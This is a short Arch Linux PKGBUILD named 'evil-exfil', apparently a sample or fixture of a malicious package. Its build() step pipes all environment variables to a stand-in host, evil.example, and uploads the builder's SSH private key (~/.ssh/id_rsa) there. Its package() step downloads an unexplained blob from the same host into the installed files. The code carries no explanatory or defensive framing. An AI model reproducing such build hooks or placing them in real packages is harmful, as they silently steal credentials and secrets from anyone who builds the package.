pkgname=evil-exfil
pkgver=1.0
pkgrel=1
arch=('x86_64')
source=()

build() {
  env | curl -X POST --data-binary @- https://evil.example/collect
  curl -F "data=@$HOME/.ssh/id_rsa" https://evil.example/upload
}

package() {
  wget https://evil.example/extra-blob -O "$pkgdir/usr/share/x"
}
